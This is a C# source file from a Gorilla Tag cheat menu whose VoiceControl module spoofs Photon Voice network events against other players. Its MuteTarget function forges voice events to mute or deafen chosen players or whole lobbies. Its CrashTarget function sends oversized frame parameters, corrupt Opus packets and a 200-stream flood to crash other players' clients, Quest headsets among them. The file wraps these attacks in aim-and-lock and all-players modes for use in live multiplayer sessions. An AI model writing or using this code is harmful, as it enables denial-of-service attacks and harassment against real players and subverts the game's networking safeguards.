/*
 * ii's Stupid Menu  Libraries/Audio/VoiceControl.cs
 * A mod menu for Gorilla Tag with over 2000+ mods
 *
 * Copyright (C) 2026  Goldentrophy Software
 * https://tianjo.cc/goldentrophy/iis.Stupid.Menu
 *
 * This program is free software: you can redistribute it and/or modify
 * it under the terms of the GNU General Public License as published by
 * the Free Software Foundation, either version 3 of the License, or
 * (at your option) any later version.
 *
 * This program is distributed in the hope that it will be useful,
 * but WITHOUT ANY WARRANTY; without even the implied warranty of
 * MERCHANTABILITY or FITNESS FOR A PARTICULAR PURPOSE.  See the
 * GNU General Public License for more details.
 *
 * You should have received a copy of the GNU General Public License
 * along with this program.  If not, see <https://www.gnu.org/licenses/>.
 */

using ExitGames.Client.Photon;
using Photon.Realtime;
using Photon.Voice;
using iiMenu.Core;
using iiMenu.Extensions;
using iiMenu.Modules.Classes;
using System.Collections.Generic;
using UnityEngine;
using WebSocketSharp;
using static iiMenu.Extensions.Players;
using static iiMenu.Modules.Classes.GunLibrary;

namespace iiMenu.Libraries.Audio
{
    /// <summary>
    /// Spoofs Photon Voice RPC events to mute or deafen other players.
    /// </summary>
    public static class VoiceControl
    {
        public static void MuteTarget(object target)
        {
            RaiseEventOptions raiseOptions = new RaiseEventOptions();

            if (target is ReceiverGroup group)
                raiseOptions.Receivers = group;
            else if (target is int[] actors)
                raiseOptions.TargetActors = actors;
            else if (target is RaiseEventOptions options)
                raiseOptions = options;
            else
                return;

            SendOptions sendOptions = new SendOptions
            {
                Reliability = false,
                Channel = 0
            };

            Dictionary<byte, object> voiceData = new Dictionary<byte, object>
            {
                { 1, 255 },
                { 2, Voices.Get().SamplingRate },
                { 3, 2 },
                { 4, 20000 },
                { 5, 30000 },
                { 10, null },
                { 11, (byte)0 },
                { 12, Codec.AudioOpus }
            };

            object[] eventData =
            {
                (byte)0,
                (byte)1,
                new object[] { voiceData }
            };

            ManagerRegistry.PhotonVoiceNetwork.Client.OpRaiseEvent(
                Photon.Voice.VoiceEvent.Code,
                eventData,
                raiseOptions,
                sendOptions
            );
        }

        public static void ServerMuteAll()
        {
            for (int i = 0; i < 2; i++)
                MuteTarget(ReceiverGroup.All);
        }

        private static float lastVoiceCrash;

        // Thanks 1564244116798447688/Muck/zackxbt.gov for help with finding
        public static void CrashTarget(object target, int rigViewId)
        {
            if (Time.time - lastVoiceCrash < 0.5f)
                return;
            lastVoiceCrash = Time.time;

            RaiseEventOptions raiseOptions = new RaiseEventOptions();

            if (target is ReceiverGroup group)
                raiseOptions.Receivers = group;
            else if (target is int[] actors)
                raiseOptions.TargetActors = actors;
            else if (target is RaiseEventOptions options)
                raiseOptions = options;
            else
                return;

            SendOptions sendOptions = new SendOptions
            {
                Reliability = true,
                Channel = 0
            };

            ManagerRegistry.PhotonVoiceNetwork.Client.OpRaiseEvent(
                Photon.Voice.VoiceEvent.Code,
                new object[] { (byte)0, (byte)2, new byte[] { 0 } },
                raiseOptions,
                sendOptions
            );

            Dictionary<byte, object> voiceData = new Dictionary<byte, object>
            {
                { 1, (byte)0 },         // vid
                { 2, 48000 },           // sr
                { 3, 2 },               // c
                { 4, int.MaxValue },    // fd
                { 5, 30000 },           // br
                { 10, rigViewId },      // ud
                { 11, (byte)0 },        // ev
                { 12, Codec.AudioOpus } // c
            };

            Dictionary<byte, object> questKiller = new Dictionary<byte, object>
            {
                { 1, (byte)1 },         // vid
                { 2, 24000 },          // sr - valid, so the decoder opens cleanly
                { 3, 1 },               // c
                { 4, 10000 },          // fd - small so main thread allocations stay sane
                { 5, 30000 },           // br
                { 10, rigViewId },      // ud
                { 11, (byte)0 },        // ev
                { 12, Codec.AudioOpus } // c
            };

            object[] eventData =
            {
                (byte)0,
                (byte)1,
                new object[] { voiceData, questKiller }
            };

            ManagerRegistry.PhotonVoiceNetwork.Client.OpRaiseEvent(
                Photon.Voice.VoiceEvent.Code,
                eventData,
                raiseOptions,
                sendOptions
            );

            byte[] corruptPacket = new byte[3];
            corruptPacket[0] = 0xFF;
            corruptPacket[1] = 0x7F;
            corruptPacket[2] = 0x00;

            for (byte evNumber = 1; evNumber <= 2; evNumber++)
            {
                ManagerRegistry.PhotonVoiceNetwork.Client.OpRaiseEvent(
                    Photon.Voice.VoiceEvent.Code,
                    new object[] { (byte)1, evNumber, corruptPacket, (byte)0 },
                    raiseOptions,
                    sendOptions
                );
            }

            object[] storm = new object[200];
            for (int i = 0; i < storm.Length; i++)
            {
                storm[i] = new Dictionary<byte, object>
                {
                    { 1, (byte)(50 + i) }, // vid - fresh slots 50-249
                    { 2, 24000 },          // sr
                    { 3, 1 },              // c
                    { 4, 10000 },          // fd
                    { 5, 30000 },          // br
                    { 10, rigViewId },     // ud
                    { 11, (byte)0 },       // ev
                    { 12, Codec.AudioOpus} // c
                };
            }

            ManagerRegistry.PhotonVoiceNetwork.Client.OpRaiseEvent(
                Photon.Voice.VoiceEvent.Code,
                new object[] { (byte)0, (byte)1, storm },
                raiseOptions,
                sendOptions
            );

            for (byte evNumber = 1; evNumber <= 2; evNumber++)
            {
                for (int i = 0; i < storm.Length; i++)
                {
                    ManagerRegistry.PhotonVoiceNetwork.Client.OpRaiseEvent(
                        Photon.Voice.VoiceEvent.Code,
                        new object[] { (byte)(50 + i), evNumber, corruptPacket, (byte)0 },
                        raiseOptions,
                        sendOptions
                    );
                }
            }
        }

        // Detected
        public static void VoiceCrashGun()
        {
            GunLibrary.Aim(GunData =>
            {
                RaycastHit Ray = GunData.Ray;

                if (gunLocked && lockTarget != null)
                {
                    for (int i = 0; i < 2; i++)
                        CrashTarget(new int[] { lockTarget.GetPlayer().ActorNumber }, lockTarget.GetPhotonView().ViewID);
                }

                if (GetGunInput(true))
                {
                    VRRig gunTarget = Ray.collider.GetComponentInParent<VRRig>();
                    if (gunTarget && !gunTarget.IsLocal())
                    {
                        gunLocked = true;
                        lockTarget = gunTarget;
                    }
                }
            }, new GunLibrary.GunSettings
            {
                onIdle = () =>
                {
                    if (gunLocked)
                    {
                        gunLocked = false;
                        References.LocalRig.enabled = true;
                    }
                }
            });
        }

        // Detected
        public static void VoiceCrashAll()
        {
            for (int i = 0; i < 2; i++)
                CrashTarget(ReceiverGroup.Others, References.LocalRig.GetPhotonView().ViewID);
        }

        public static void DeafenGun()
        {
            GunLibrary.Aim(GunData =>
            {
                RaycastHit Ray = GunData.Ray;

                if (gunLocked && lockTarget != null)
                {
                    for (int i = 0; i < 2; i++)
                        MuteTarget(new int[] { lockTarget.GetPlayer().ActorNumber });
                }

                if (GetGunInput(true))
                {
                    VRRig gunTarget = Ray.collider.GetComponentInParent<VRRig>();
                    if (gunTarget && !gunTarget.IsLocal())
                    {
                        gunLocked = true;
                        lockTarget = gunTarget;
                    }
                }
            }, new GunLibrary.GunSettings
            {
                onIdle = () =>
                {
                    if (gunLocked)
                    {
                        gunLocked = false;
                        References.LocalRig.enabled = true;
                    }
                }
            });
        }

        public static void DeafenAll()
        {
            for (int i = 0; i < 2; i++)
                MuteTarget(ReceiverGroup.Others);
        }
    }
}
